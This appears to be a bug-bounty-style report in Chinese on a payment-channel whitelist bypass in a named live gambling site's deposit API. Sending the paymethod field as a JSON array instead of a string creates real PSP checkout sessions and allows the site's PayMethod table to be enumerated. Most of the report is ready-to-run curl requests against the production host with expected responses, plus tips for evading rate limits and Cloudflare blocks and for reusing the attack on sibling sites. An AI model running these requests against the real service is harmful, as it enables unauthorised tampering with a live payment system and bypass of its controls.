# flex.ego.games 充值 paymethod 标量/数组类型混淆（绕过通道白名单，可批量枚举 PayMethod 表）

> 核心：同一个通道值，**标量**提交被 `1000135 Payment system not supported` 拒绝，**JSON 数组**提交则真实建单并返回可支付 PSP 会话。
> 数组按 IN 语义展开、并按**表行序取首个命中行**；标量白名单判断被完全跳过。

## 一、前置条件

1. 一个**自助注册**账号（fast_registration），profile 必须补全（`name/surname/city/address/postcode/state 2~3 位大写/gender/birthday`，否则回 `2000055`）；拿 Bearer JWT。
2. 固定头：`Authorization: Bearer <JWT>`、`x-origin: https://<主站域>`、`x-tz: -60`、`Content-Type: application/json`。
3. `--noproxy '*'`（或 urllib `ProxyHandler({})`）**直连**；串行 ≥4s。出口 IP 不能被 Cloudflare 全站封（403/4543B 是出口被封，不是漏洞不存在）。
4. 已知一个**真实存在**的通道标识与一个**在售**通道（从充值页配置/前端 bundle/财务流水取）。

## 二、复现步骤（标量 vs 数组，同 body 只改类型）

```bash
T=https://flex.ego.games; TK='<Bearer JWT>'
C=(-sS --noproxy '*' -H "Authorization: Bearer $TK" -H 'x-origin: https://ego.games' -H 'x-tz: -60' -H 'Content-Type: application/json')

# 0) 标量（阴性/基线）：应被白名单拒绝
curl "${C[@]}" -X POST "$T/en-ie/user/wallet/deposit" -d '{
  "amount":20,"deposit_currency":"EUR","deposit_country":"IE","paymethod":"skrill"}'
# 期望：200 / 67B / md5 f1dd65a741918d69
# {"error":{"code":1000135,"message":"Payment system not supported"}}

# 1) 数组（核心）：同一值 + 一个在售通道作第二元素
curl "${C[@]}" -X POST "$T/en-ie/user/wallet/deposit" -d '{
  "amount":20,"deposit_currency":"EUR","deposit_country":"IE",
  "paymethod":["skrill","corefy_iframe"]}'
# 期望：200 / 144B
# {"result":{"url":"https://pay.skrill.com/app/?sid=...","alias":"EG_PM2OL102O1T#68707640","method":"GET","post":{}}}
```

### 2) 落库语义确认（关键，不能只看 200）

```bash
curl "${C[@]}" -X POST "$T/en-ie/user/history/finance" -d '{
  "type":"deposit","period":"specific","datefrom":"2026-01-01","dateto":"2026-12-31",
  "_page":1,"_pagesize":300}'
```

判据：该 `oid` 行的 `paymethod` 字段 = **实际命中的表行**：
- `["skrill","corefy_iframe"]` → 回读 `"Skrill"`（**不是** `"Cards"`）⇒ 确实执行了单值不可达的 Skrill 通道，非 corefy 回落；
- `["payler_openbanking","corefy_iframe"]` → 回读 `"Openbanking"`；
- `["ebp_bnppaybybank","corefy_iframe"]` → 回读 `"Pay Bank"`；
- 对照：单发 `"corefy_iframe"` → 回读 `"Cards"`。

**回读 `"Cards"` 表示候选在 `type='deposit' & currency='EUR'` 的 PayMethod 表中不存在**（这就是存在性 oracle 的判据）。

## 三、存在性 oracle（可批量枚举 PayMethod 表）

每请求测 15 个名字，把候选放在数组第一位、`corefy_iframe` 作兜底第二元素：

| 批次 | 候选 | 回读 | 结论 |
|---|---|---|---|
| bA 本地结算语义 | `admin/bonus/wallet/balance/safebox/internal/invoice/cash/credit/test/sandbox/manual_deposit/offline_deposit/local_bank/settle_manual` | 全部 `"Cards"` | 15 个本地结算语义名在 deposit 侧**均不存在**（该方向直接判死，不是未测） |
| bB | `bank_transfer` | `"Skrill"` | 命中 |
| bC | `ebp_payler` | `"Pay Bank"` | 命中 |
| 行序 | `["payler_openbanking","skrill","ebp_bnppaybybank","corefy_iframe"]` | 首个存在行 `payler_openbanking` 生效 | 证明按 IN + 行序取首行 |

## 四、机理边界（阴性，划清范围）

```json
{"paymethod":{"$ne":null}}
{"paymethod":{"$like":"%"}}
{"paymethod":{"$in":["ebp_bnppaybybank","corefy_iframe"]}}
```
→ 全部 `200 / 500 "Invalid value"`，无 alias、无订单行。
**只有 JSON 数组通过 joi 的 array 类型并被 ORM 当 IN 展开；操作符注入不进 SQL。**

## 五、零增量核对（必须做，防误报成上分）

```bash
curl "${C[@]}" "$T/en-ie/user/balance"
# 期望恒 200 / 163B / md5 a2304e4221fca132：
# {"result":{"currency":"EUR","balance":0,"loyalty":0,"bonus":0,"bonus_sport":0,"overdraft":0,
#  "freerounds":0,"total_bonus":0,"total_balance":0,"withdraw_allowed":0}}
```
finance 末次 `total=20`，SUCCESS 行 0（命中通道全 pending/error）⇒ **不产生上分、不产生本地结算**。
`payler_openbanking` 通道 PSP 侧不通（客户端 26.8s/62.6s 超时，末次 `{"error":{"code":"UNKNOWN_ERROR","message":"Error: read ECONNRESET"}}`），但白名单确实被绕过且已落本地账本行。

## 六、判据速记

| 观察 | 含义 |
|---|---|
| 同一通道值标量 → 1000135，数组 → 200 | 同一校验点对两种 JSON 类型语义不一致（类型混淆） |
| 数组响应返回真实 alias + 可支付 session | 已真实建单，不是 dry-run |
| finance 回读 paymethod 随数组元素变化 | 服务端按元素解析通道，落库口径与白名单口径脱节 |
| 回读恒为 `"Cards"` | 候选不在该币种/类型的 PayMethod 表里 |
| 余额 md5 不变 | 建单 ≠ 入金；不要报成「免费充值」 |

## 七、失败常见原因

1. **通道值不在该部署的 PayMethod 表** → 标量和数组都 `1000135`；先用 oracle 判存在性。
2. **数组第二元素不是「在售通道」** → 能 200 但拿不到 session，或直接 5xx。
3. **缺 `x-origin`/`x-tz`，或 profile 未补全** → 通用错误 / `2000055`，看起来像通道不支持。
4. **走代理 / 并发过快** → 响应漂移或风控；`--noproxy '*'` + ≥4s 串行。
5. **出口被 CF 封** → 全站 403/4543B，换出口再来，别当阴性结论。
6. **只看到 200 就下结论** → 必须用 finance 回读做第二判据。
7. **误当入金成功** → 余额不漂移；真正入账还要完成 PSP 支付。

## 八、影响与边界

- **影响**：通道白名单（`Payment system not supported`）被数组形态绕过，落单单据的通道归属由客户端数组元素决定 ⇒ 可绕过地区/通道管控、以**任意低权限账号签发非预期 PSP 收银台会话**（第三方独立 PSP，如 `pay.skrill.com`）、打乱通道对账、绕过单通道限额/维护态。
- **边界**：未验证到零成本真实入金；全轮余额恒 0、无 success 记账 ⇒ **不构成上分**。
- **定级**：medium（业务逻辑 / 输入校验）。

## 九、关联

同族站点只需改 `T` 与 locale 段；判据不变（标量拒 / 数组过 / finance 回读）。同站其他资金面缺陷（deposit alias 跨账号、通道字段零白名单等）另行归档，不在本条混述。